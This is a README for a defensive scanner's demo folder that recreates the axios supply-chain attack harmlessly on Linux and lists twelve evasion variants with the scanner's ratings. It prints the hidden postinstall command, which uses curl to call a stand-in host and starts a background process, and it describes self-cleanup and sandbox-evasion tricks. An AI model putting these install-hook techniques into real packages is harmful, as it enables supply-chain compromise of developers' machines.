# Case: axios, March 2026

On 31 March 2026 someone published axios 1.14.1 and 0.30.4 through a hijacked maintainer account. The code of axios was unchanged. The new versions only added one dependency, `plain-crypto-js`, whose install script loaded a remote access trojan. ([post mortem](https://github.com/axios/axios/issues/10636), [GHSA-fw8c-xr5c-95f9](https://github.com/advisories/GHSA-fw8c-xr5c-95f9))

This folder rebuilds the behavior on Linux. It contains none of the original code and is harmless by construction: the script does nothing outside the pkgsnitch sandbox, its host name is under `.invalid` and can never resolve, and nothing that is downloaded would be run.

| Original | Here |
|---|---|
| `axios` 1.14.0 and 1.14.1 | `pkgsnitch-case-http` 1.14.0 and 1.14.1 |
| `plain-crypto-js` 4.2.1, `postinstall: node setup.js` | `pkgsnitch-case-crypto` 4.2.1, the same hook, bundled so that no registry is needed |
| strings hidden as reversed Base64 plus XOR | strings hidden as reversed Base64 |
| loads a Python program with `curl` and starts it in the background | the same command line, but it starts `python3 -c pass` |
| deletes `setup.js`, replaces `package.json` with a clean copy | the same |
| branches for Windows and macOS | left out, the sandbox is Linux |

The strings hidden in `setup.js`:

```
curl -o /tmp/pkgsnitch-case.txt -d product2 -s http://c2.pkgsnitch-case.invalid:8000/stage2 && nohup python3 -c pass > /dev/null 2>&1 &
package.md
package.json
```

Try it:

```
sh demo/axios-2026/pack.sh
pkgsnitch diff --explain pkgsnitch-case-http-1.14.0.tgz pkgsnitch-case-http-1.14.1.tgz
```

pkgsnitch 0.3.0 rated this pair `medium`, which does not fail a check. Since 0.4.0 it is `critical`.

## Variants

`variants.sh` builds twelve more pairs that answer the obvious question: what if the attacker had done it another way? Their install hook is the same in both versions, so only the behavior can give them away.

| Variant | What the new version does | 0.3.0 | 0.4.0 |
|---|---|---|---|
| `curl` | starts `curl` from a shell | medium | critical |
| `wget` | the same with `wget` | medium | critical |
| `encoded` | hides the command as Base64 and pipes it into `sh` | medium | critical |
| `renamed` | copies `curl` to another name first | medium | high |
| `node` | uses the HTTP client of Node.js | high | high |
| `python` | uses Python | high | high |
| `shell` | uses `/dev/tcp` of bash | high | high |
| `address` | connects to an IP address without a name | high | high |
| `tracks` | only cleans up, through `rm` and `mv` from another directory | medium | high |
| `build` | ordinary build clean-up, must not fail a check | medium | medium |
| `later` | waits for a date, stays unseen | info | info |
| `watched` | notices the tracing and does nothing, stays unseen | info | info |

A check fails from `high` upwards.
